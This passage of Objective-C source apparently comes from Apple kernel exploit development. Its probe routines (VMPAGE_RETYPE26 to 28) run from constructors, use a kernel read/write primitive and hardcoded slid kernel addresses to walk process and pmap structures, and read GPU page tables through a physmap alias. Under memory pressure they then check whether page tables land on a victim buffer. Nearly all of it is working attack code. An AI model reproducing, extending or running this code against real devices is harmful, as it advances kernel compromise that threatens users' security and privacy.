                if (p2 >= guard) { PLog(@"ATT%d L2 tbl PA=%#llx out of guard (skip)", a, p2);
                                  (void)[dev newBufferWithLength:(32<<20) options:MTLResourceStorageModePrivate]; continue; }
                if (!RawRead(p2 + delta + ((v>>14)&0x7ff)*8, &ue2, 8)) { PLog(@"ATT%d l2 alias read fail", a); continue; }
                if ((ue2&3)!=3) { PLog(@"ATT%d e2 invalid %#llx", a, ue2); continue; }
                uint64_t leaf = ue2 & tm;
                // leaf content check only when safely inside the guard
                BOOL leafOk = NO; uint64_t word = 0;
                if (leaf < guard) {
                    leafOk = RawRead(leaf + delta, &word, 8);
                    if (!leafOk || word != canary) {
                        PLog(@"ATT%d leaf=%#llx leafOk=%d word=%#llx != canary -> skip", a, leaf, leafOk, word);
                        continue;
                    }
                } else {
                    PLog(@"ATT%d leaf PA=%#llx out of guard (content unverified)", a, leaf);
                }
                victim = b; uva = v; victimPA = leaf; l1pa = p1; l2pa = p2;
                PLog(@"ATT%d PICK userVA=%#llx PA=%#llx L1=%#llx L2=%#llx leafVerified=%d",
                     a, v, leaf, p1, p2, leafOk);
            }
            if (!victim) { PLog(@"no in-guard victim after %d attempts", attempts); exit(6); }
            PLog(@"VICTIM userVA=%#llx PA=%#llx attempts=%d", uva, victimPA, attempts);

            #define SAMPLE26(tag) do { \
                uint64_t pn = victimPA >> 14; \
                if (pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t raw[8]; memset(raw, 0, sizeof raw); \
                    BOOL ok = RawRead(meta, raw, 64); \
                    uint8_t qs = (uint8_t)((raw[5] >> 16) & 0xff); \
                    uint16_t wire = (uint16_t)(raw[5] & 0xffff); \
                    uint8_t fl = (uint8_t)((raw[5] >> 24) & 0xff); \
                    PLog(@"SAMPLE %-10s qs=%u wire=%u fl=%#x ok=%d raw2=%016llx raw3=%016llx raw5=%016llx", \
                         tag, qs & 0xf, wire, fl, ok, raw[2], raw[3], raw[5]); \
                } else { PLog(@"SAMPLE %-10s pn=%#llx OUT OF vm_pages", tag, pn); } \
            } while (0)

            SAMPLE26("t0");
            int64_t lvl = 0; size_t lsz = sizeof lvl;
            sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
            PLog(@"LVL start=%lld", (long long)lvl);

            NSMutableArray *hold = [NSMutableArray array];
            id<MTLBuffer> src1m = [dev newBufferWithLength:(1<<20) options:MTLResourceStorageModeShared];
            memset(src1m.contents, 0x5A, 1<<20);
            int reached = 0, qsChanged = 0, lastQs = -1;
            for (int r = 0; r < 320; ++r) {
                id<MTLBuffer> P = [dev newBufferWithLength:(16<<20) options:MTLResourceStorageModePrivate];
                if (!P) { PLog(@"RAMP alloc FAIL r=%d", r); break; }
                {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLBlitCommandEncoder> be = [cb blitCommandEncoder];
                    NSUInteger total = P.length, off = 0, srcLen = src1m.length;
                    while (off < total) {
                        NSUInteger chunk = MIN(srcLen, total - off);
                        [be copyFromBuffer:src1m sourceOffset:0 toBuffer:P destinationOffset:off size:chunk];
                        off += chunk;
                    }
                    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
                    if (cb.status != MTLCommandBufferStatusCompleted) { PLog(@"RAMP blit FAIL r=%d", r); break; }
                }
                [hold addObject:P];
                if (r % 2 == 1) {
                    sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
                    uint64_t pn = victimPA >> 14;
                    if (pn >= firstPnum && pn < (uint64_t)firstPnum + count) {
                        uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL;
                        uint64_t raw[8]; memset(raw, 0, sizeof raw);
                        RawRead(meta, raw, 64);
                        int qs = (int)((raw[5] >> 16) & 0xff) & 0xf;
                        if (qs != lastQs) {
                            PLog(@"RAMP qs CHANGE r=%d lvl=%lld qs=%d wire=%u raw5=%016llx",
                                 r, (long long)lvl, qs, (unsigned)(raw[5] & 0xffff), raw[5]);
                            lastQs = qs; qsChanged++;
                        }
                    }
                    if (lvl < 25) { reached = 1; PLog(@"RAMP PRESSURE REACHED r=%d lvl=%lld held=%luMB",
                                                       r, (long long)lvl, (unsigned long)(r+1)*16); break; }
                }
            }
            PLog(@"RAMP done reached=%d qsChanges=%d held=%luMB", reached, qsChanged, (unsigned long)hold.count*16);
            SAMPLE26("after-ramp");
            for (int t = 0; t < 20; ++t) {
                usleep(200000);
                SAMPLE26("hold");
            }
            [hold removeAllObjects];
            SAMPLE26("end");
            PLog(@"VMPAGE_RETYPE26 done");
            UATWriteReport(@"vmpage_retype26.log");
            exit(0);
        }
    });
}
__attribute__((constructor(131)))
static void VmpageRetype26Ctor(void){ VmpageRetype26Entry(); }

// ============================================================================
// VMPAGE_RETYPE27: PT_LANDED detector v3 — victim PA via GPU page-table walk.
//
//   RETYPE26 showed the user pmap L1 table page sits above the physmap
//   aperture (PA 0x10278a44000, 9.61GiB — 48 fresh buffers all shared the
//   same L1 table), so the user-page-table walk is unusable this boot.
//   But the GPU page tables (TTBAT -> ctx root -> L1 -> L2) were allocated
//   low in every previous boot (3.4..7.7 GiB), well inside the aperture.
//   So: snapshot TTBAT ctx valid bits, create Metal device + submit, find the
//   ctx slot that turned valid (fallback: highest valid), walk GPU tables to
//   the leaf PA for our 16KB Shared buffer, then sample that page's vm_page
//   metadata (qs/wire/flags) through pagesPtr (a plain kernel VA, no alias).
//   Every alias PA is guard-checked against ALIAS_MAX_PA (default 9 GiB).
//   Launch with env VMPAGE_RETYPE27=1.
// ============================================================================
static void VmpageRetype27Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-retype27") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_RETYPE27") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_RETYPE27 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_retype27.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            PLog(@"VMGLOB firstPnum=%#x count=%u pagesPtr=%#llx",
                 firstPnum, count, pagesPtr);

            // pmap root VA and its pa-derived delta are NOT needed: GPU walk
            // only. But read pmap+0/8 just to log (kernel VA read, safe).
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);

            uint64_t guard = 0x10240000000ULL;   // 9 GiB above DRAM base
            const char *genv = getenv("ALIAS_MAX_PA");
            if (genv) { uint64_t g = 0; if (sscanf(genv, "%llx", (unsigned long long *)&g) == 1 && g) guard = g; }

            // snapshot TTBAT ctx valid bits BEFORE creating our device
            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t w0[128]; memset(w0, 0, sizeof w0);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w0[i], 8);
            int prevValid = 0;
            for (int c = 0; c < 64; ++c) if (w0[c*2] & 1) prevValid++;
            PLog(@"TTBAT=%#llx preValid=%d", TTBAT, prevValid);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            uint64_t canary = 0xCAFE27272727BEEFULL;
            for (int i = 0; i < 2048; ++i) ((uint64_t *)buf.contents)[i] = canary;
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            PLog(@"BUF userVA=%#llx gpuVA=%#llx canary=%#llx", uva, gva, ((uint64_t*)buf.contents)[0]);

            // snapshot TTBAT again, find newly valid slot (else highest valid)
            uint64_t w[128]; memset(w, 0, sizeof w);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c) {
                if ((w[c*2] & 1) && !(w0[c*2] & 1)) { slot = c; break; }
            }
            if (slot < 0) { for (int c = 0; c < 64; ++c) if (w[c*2] & 1) slot = c; }
            if (slot < 0) { PLog(@"no valid ctx slot"); exit(5); }
            uint64_t d0 = w[slot*2];
            uint64_t gpuRootPA = d0 & 0x3FFFFFFC000ULL;
            PLog(@"CTX slot=%d d0=%016llx gpuRootPA=%#llx", slot, d0, gpuRootPA);

            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t gl0 = (gva >> 36) & 0x7ff, gl1 = (gva >> 25) & 0x7ff, gl2 = (gva >> 14) & 0x7ff;
            PLog(@"GPU walk idx l0=%llu l1=%llu l2=%llu", gl0, gl1, gl2);

            // guarded alias read helper macro (abort walk if any table is out)
            #define GUARDED_READ(pa, out, sz, tag) \
                (((pa) && ((pa) & 0x3fff) == 0 && (pa) < guard) \
                    ? RawRead((pa) + delta, (out), (sz)) \
                    : (PLog(@"WALK %s: PA=%#llx not guarded (guard=%#llx)", tag, (uint64_t)(pa), guard), NO))

            uint64_t leafPA = 0;
            uint64_t e0 = 0, e1 = 0, e2 = 0, l1pa = 0, l2pa = 0;
            uint64_t groot[2048]; memset(groot, 0, sizeof groot);
            if (!GUARDED_READ(gpuRootPA, groot, 0x4000, "root")) { PLog(@"root read skipped"); exit(7); }
            e0 = groot[gl0];
            PLog(@"L0 e0=%016llx", e0);
            if ((e0 & 3) == 3) {
                l1pa = e0 & tm;
                uint64_t l1t[2048]; memset(l1t, 0, sizeof l1t);
                if (!GUARDED_READ(l1pa, l1t, 0x4000, "l1")) { PLog(@"l1 skipped"); exit(8); }
                e1 = l1t[gl1];
                PLog(@"L1 e1=%016llx", e1);
                if ((e1 & 3) == 3) {
                    l2pa = e1 & tm;
                    uint64_t l2t[2048]; memset(l2t, 0, sizeof l2t);
                    if (!GUARDED_READ(l2pa, l2t, 0x4000, "l2")) { PLog(@"l2 skipped"); exit(9); }
                    e2 = l2t[gl2];
                    PLog(@"L2 e2=%016llx", e2);
                    if ((e2 & 3) == 3) leafPA = e2 & tm;
                }
            }
            if (!leafPA) { PLog(@"GPU walk failed to find leaf"); exit(10); }
            PLog(@"VICTIM userVA=%#llx PA=%#llx (root=%#llx l1=%#llx l2=%#llx)",
                 uva, leafPA, gpuRootPA, l1pa, l2pa);

            // one guarded leaf content check (canary) to prove identity
            {
                uint64_t word = 0;
                if (leafPA < guard) {
                    BOOL ok = RawRead(leafPA + delta, &word, 8);
                    PLog(@"LEAFCHECK ok=%d word=%#llx match=%d", ok, word,
                         (word == ((uint64_t*)buf.contents)[0]) ? 1 : 0);
                } else {
                    PLog(@"LEAFCHECK skipped: leafPA=%#llx above guard", leafPA);
                }
            }

            #define SAMPLE27(tag) do { \
                uint64_t pn = leafPA >> 14; \
                if (pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t raw[8]; memset(raw, 0, sizeof raw); \
                    BOOL ok = RawRead(meta, raw, 64); \
                    uint8_t qs = (uint8_t)((raw[5] >> 16) & 0xff); \
                    uint16_t wire = (uint16_t)(raw[5] & 0xffff); \
                    uint8_t fl = (uint8_t)((raw[5] >> 24) & 0xff); \
                    PLog(@"SAMPLE %-10s qs=%u wire=%u fl=%#x ok=%d raw2=%016llx raw3=%016llx raw5=%016llx", \
                         tag, qs & 0xf, wire, fl, ok, raw[2], raw[3], raw[5]); \
                } else { PLog(@"SAMPLE %-10s pn=%#llx OUT OF vm_pages", tag, (leafPA>>14)); } \
            } while (0)

            SAMPLE27("t0");
            int64_t lvl = 0; size_t lsz = sizeof lvl;
            sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
            PLog(@"LVL start=%lld", (long long)lvl);

            NSMutableArray *hold = [NSMutableArray array];
            id<MTLBuffer> src1m = [dev newBufferWithLength:(1<<20) options:MTLResourceStorageModeShared];
            memset(src1m.contents, 0x5A, 1<<20);
            int reached = 0, qsChanges = 0, lastQs = -1;
            for (int r = 0; r < 320; ++r) {
                id<MTLBuffer> P = [dev newBufferWithLength:(16<<20) options:MTLResourceStorageModePrivate];
                if (!P) { PLog(@"RAMP alloc FAIL r=%d", r); break; }
                {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLBlitCommandEncoder> be = [cb blitCommandEncoder];
                    NSUInteger total = P.length, off = 0, srcLen = src1m.length;
                    while (off < total) {
                        NSUInteger chunk = MIN(srcLen, total - off);
                        [be copyFromBuffer:src1m sourceOffset:0 toBuffer:P destinationOffset:off size:chunk];
                        off += chunk;
                    }
                    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
                    if (cb.status != MTLCommandBufferStatusCompleted) { PLog(@"RAMP blit FAIL r=%d", r); break; }
                }
                [hold addObject:P];
                if (r % 2 == 1) {
                    sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
                    uint64_t pn = leafPA >> 14;
                    if (pn >= firstPnum && pn < (uint64_t)firstPnum + count) {
                        uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL;
                        uint64_t raw[8]; memset(raw, 0, sizeof raw);
                        RawRead(meta, raw, 64);
                        int qs = (int)((raw[5] >> 16) & 0xff) & 0xf;
                        if (qs != lastQs) {
                            PLog(@"RAMP qs CHANGE r=%d lvl=%lld qs=%d wire=%u raw5=%016llx",
                                 r, (long long)lvl, qs, (unsigned)(raw[5] & 0xffff), raw[5]);
                            lastQs = qs; qsChanges++;
                        }
                    }
                    if (lvl < 25) { reached = 1; PLog(@"RAMP PRESSURE REACHED r=%d lvl=%lld held=%luMB",
                                                       r, (long long)lvl, (unsigned long)(r+1)*16); break; }
                }
            }
            PLog(@"RAMP done reached=%d qsChanges=%d held=%luMB", reached, qsChanges, (unsigned long)hold.count*16);
            SAMPLE27("after-ramp");
            for (int t = 0; t < 20; ++t) {
                usleep(200000);
                SAMPLE27("hold");
            }
            [hold removeAllObjects];
            SAMPLE27("end");
            PLog(@"VMPAGE_RETYPE27 done");
            UATWriteReport(@"vmpage_retype27.log");
            exit(0);
        }
    });
}
__attribute__((constructor(132)))
static void VmpageRetype27Ctor(void){ VmpageRetype27Entry(); }

// ============================================================================
// VMPAGE_RETYPE28: PT_LANDED detector v4 — page CONTENT classification.
//
//   RETYPE27 proved the GPU-page-table route works and that vm_page qs/wire
//   alone stay flat under 4.4GB pressure (qs=10 wire=0 throughout). This probe
//   adds the actual 16e Run-193 judgement: read the victim page's CONTENT and
//   classify it.
//
//   Safety: once a PA has been read successfully through the physmap alias in
//   this boot, re-reading that SAME PA is safe (aperture coverage per-PA is a
//   boot-time property). So we validate the leaf once, then re-read freely.
//
//   Two victims (both 16KB, GPU-touched) to double the observable surface and
//   to compare qs between storage modes:
//     V0 = MTLResourceStorageModeShared
//     V1 = MTLResourceStorageModePrivate
//
//   Classification of the first 64B:
//     MAGIC  : qword0 == canary
//     ZERO   : all 64B zero
//     PTE    : >=2 qwords with (v&3)==3 and (v&tm) inside vm_pages range
//     OTHER  : anything else (logged raw)
//
//   Launch with env VMPAGE_RETYPE28=1.
// ============================================================================
static void VmpageRetype28Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-retype28") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_RETYPE28") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_RETYPE28 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_retype28.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            uint64_t vmLo = (uint64_t)firstPnum << 14;
            uint64_t vmHi = (uint64_t)(firstPnum + count) << 14;
            PLog(@"ROOT delta=%#llx VMGLOB firstPnum=%#x count=%u range=[%#llx,%#llx)",
                 delta, firstPnum, count, vmLo, vmHi);

            uint64_t guard = 0x10240000000ULL;   // +9GiB, see APERTURE_BOUNDS25
            const char *genv = getenv("ALIAS_MAX_PA");
            if (genv) { uint64_t g = 0; if (sscanf(genv, "%llx", (unsigned long long *)&g)==1 && g) guard = g; }

            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t w0[128]; memset(w0, 0, sizeof w0);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w0[i], 8);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;

            // two victims
            id<MTLBuffer> vs[2] = {nil, nil};
            uint64_t vpa[2] = {0, 0}, vgva[2] = {0, 0}, vuva[2] = {0, 0};
            uint64_t vcan[2] = {0xCAFE28282828BEEFULL, 0xCAFE28282828C0DEULL};
            const char *vname[2] = {"V0-shared", "V1-private"};
            vs[0] = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
            vs[1] = [dev newBufferWithLength:16384 options:MTLResourceStorageModePrivate];
            if (!vs[0] || !vs[1]) { PLog(@"victim alloc fail"); exit(5); }
            for (int k = 0; k < 2; ++k) {
                vgva[k] = (uint64_t)vs[k].gpuAddress;
                vuva[k] = (uint64_t)vs[k].contents;   // 0 for private
            }
            // fill shared inline; fill private via blit
            for (int i = 0; i < 2048; ++i) ((uint64_t *)vs[0].contents)[i] = vcan[0];
            id<MTLBuffer> src1m = [dev newBufferWithLength:(1<<20) options:MTLResourceStorageModeShared];
            {
                // seed 1MB with the private canary pattern
                uint64_t *p = (uint64_t *)src1m.contents;
                for (int i = 0; i < (1<<20)/8; ++i) p[i] = vcan[1];
            }
            {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLBlitCommandEncoder> be = [cb blitCommandEncoder];
                [be copyFromBuffer:src1m sourceOffset:0 toBuffer:vs[1] destinationOffset:0 size:16384];
                [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:vs[0] offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding];
                id<MTLComputeCommandEncoder> en2 = [cb computeCommandEncoder];
                [en2 setComputePipelineState:pso];
                [en2 setBuffer:vs[1] offset:0 atIndex:0];
                [en2 dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en2 endEncoding];
                [cb commit]; [cb waitUntilCompleted];
            }
            PLog(@"VICTIMS gva0=%#llx gva1=%#llx uva0=%#llx", vgva[0], vgva[1], vuva[0]);

            // find new ctx slot
            uint64_t w[128]; memset(w, 0, sizeof w);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c) if ((w[c*2] & 1) && !(w0[c*2] & 1)) { slot = c; break; }
            if (slot < 0) for (int c = 0; c < 64; ++c) if (w[c*2] & 1) slot = c;
            if (slot < 0) { PLog(@"no ctx"); exit(6); }
            uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
            PLog(@"CTX slot=%d d0=%016llx gpuRootPA=%#llx", slot, w[slot*2], gpuRootPA);

            const uint64_t tm = 0x0000ffffffffc000ULL;
            int walkedOk = 0;
            for (int k = 0; k < 2 && !walkedOk; ++k) {
                uint64_t gva = vgva[k];
                uint64_t gl0=(gva>>36)&0x7ff, gl1=(gva>>25)&0x7ff, gl2=(gva>>14)&0x7ff;
                if (gpuRootPA >= guard) { PLog(@"%s root out of guard", vname[k]); continue; }
                uint64_t groot[2048]; memset(groot,0,sizeof groot);
                if (!RawRead(gpuRootPA + delta, groot, 0x4000)) { PLog(@"%s root read fail", vname[k]); continue; }
                uint64_t e0 = groot[gl0];
                if ((e0&3)!=3) { PLog(@"%s e0 invalid %#llx", vname[k], e0); continue; }
                uint64_t l1pa = e0 & tm;
                if (l1pa >= guard) { PLog(@"%s l1 out of guard %#llx", vname[k], l1pa); continue; }
                uint64_t l1t[2048]; memset(l1t,0,sizeof l1t);
                if (!RawRead(l1pa + delta, l1t, 0x4000)) { PLog(@"%s l1 read fail", vname[k]); continue; }
                uint64_t e1 = l1t[gl1];
                if ((e1&3)!=3) { PLog(@"%s e1 invalid %#llx", vname[k], e1); continue; }
                uint64_t l2pa = e1 & tm;
                if (l2pa >= guard) { PLog(@"%s l2 out of guard %#llx", vname[k], l2pa); continue; }
                uint64_t l2t[2048]; memset(l2t,0,sizeof l2t);
                if (!RawRead(l2pa + delta, l2t, 0x4000)) { PLog(@"%s l2 read fail", vname[k]); continue; }
                uint64_t e2 = l2t[gl2];
                if ((e2&3)!=3) { PLog(@"%s e2 invalid %#llx", vname[k], e2); continue; }
                vpa[k] = e2 & tm;
                PLog(@"%s WALK e0=%016llx e1=%016llx e2=%016llx PA=%#llx (root=%#llx l1=%#llx l2=%#llx)",
                     vname[k], e0, e1, e2, vpa[k], gpuRootPA, l1pa, l2pa);
                if (vpa[k] >= guard) { PLog(@"%s leaf above guard, content unreadable", vname[k]); continue; }
                uint64_t wd = 0;
                BOOL ok = RawRead(vpa[k] + delta, &wd, 8);
                // the probe shader does o[0] ^= 1, so the landed value is canary^1
                PLog(@"%s LEAFCHECK ok=%d word=%#llx expect=%#llx match=%d",
                     vname[k], ok, wd, vcan[k] ^ 1ULL, (wd == (vcan[k] ^ 1ULL)) ? 1 : 0);
                if (ok && wd == (vcan[k] ^ 1ULL)) walkedOk = 1;
            }
            if (!walkedOk) { PLog(@"no verified victim"); exit(7); }

            // classification helpers
            #define CLS_VICTIM(k, tag) do { \
                if (!vpa[k]) { PLog(@"CLS %-10s %s no PA", tag, vname[k]); } \
                else { \
                    uint64_t buf8[8]; memset(buf8, 0, sizeof buf8); \
                    BOOL ok = RawRead(vpa[k] + delta, buf8, 64); \
                    int pte = 0, nz = 0; \
                    for (int i2 = 0; i2 < 8; ++i2) { \
                        uint64_t v2 = buf8[i2]; \
                        if (v2) nz++; \
                        uint64_t pa2 = v2 & tm; \
                        if ((v2 & 3) == 3 && pa2 >= vmLo && pa2 < vmHi) pte++; \
                    } \
                    const char *cls = "OTHER"; \
                    if (!ok) cls = "READFAIL"; \
                    else if ((buf8[0] == vcan[k] || buf8[0] == (vcan[k] ^ 1ULL)) && !pte) cls = "MAGIC"; \
                    else if (nz == 0) cls = "ZERO"; \
                    else if (pte >= 2) cls = "PTE"; \
                    PLog(@"CLS %-10s %-10s ok=%d pte=%d nz=%d cls=%s q0=%016llx q1=%016llx q2=%016llx q7=%016llx", \
                         tag, vname[k], ok, pte, nz, cls, buf8[0], buf8[1], buf8[2], buf8[7]); \
                } \
            } while (0)

            #define META_VICTIM(k, tag) do { \
                uint64_t pn = vpa[k] >> 14; \
                if (pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t raw[8]; memset(raw, 0, sizeof raw); \
                    BOOL ok = RawRead(meta, raw, 64); \
                    uint8_t qs = (uint8_t)((raw[5] >> 16) & 0xff); \
                    PLog(@"META %-10s %-10s qs=%u wire=%u fl=%#x ok=%d raw5=%016llx", \
                         tag, vname[k], qs & 0xf, (unsigned)(raw[5] & 0xffff), \
                         (unsigned)((raw[5] >> 24) & 0xff), ok, raw[5]); \
                } \
            } while (0)

            int64_t lvl = 0; size_t lsz = sizeof lvl;
            sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
            PLog(@"LVL start=%lld", (long long)lvl);
            for (int k = 0; k < 2; ++k) { if (vpa[k]) { META_VICTIM(k, "t0"); CLS_VICTIM(k, "t0"); } }

            NSMutableArray *hold = [NSMutableArray array];
            int counts[5] = {0,0,0,0,0};  // MAGIC ZERO PTE OTHER READFAIL
            int reached = 0;
            for (int r = 0; r < 320; ++r) {
                id<MTLBuffer> P = [dev newBufferWithLength:(16<<20) options:MTLResourceStorageModePrivate];
                if (!P) { PLog(@"RAMP alloc FAIL r=%d", r); break; }
                {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLBlitCommandEncoder> be = [cb blitCommandEncoder];
                    NSUInteger total = P.length, off = 0, srcLen = src1m.length;
                    while (off < total) {
                        NSUInteger chunk = MIN(srcLen, total - off);
                        [be copyFromBuffer:src1m sourceOffset:0 toBuffer:P destinationOffset:off size:chunk];
                        off += chunk;
                    }
                    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
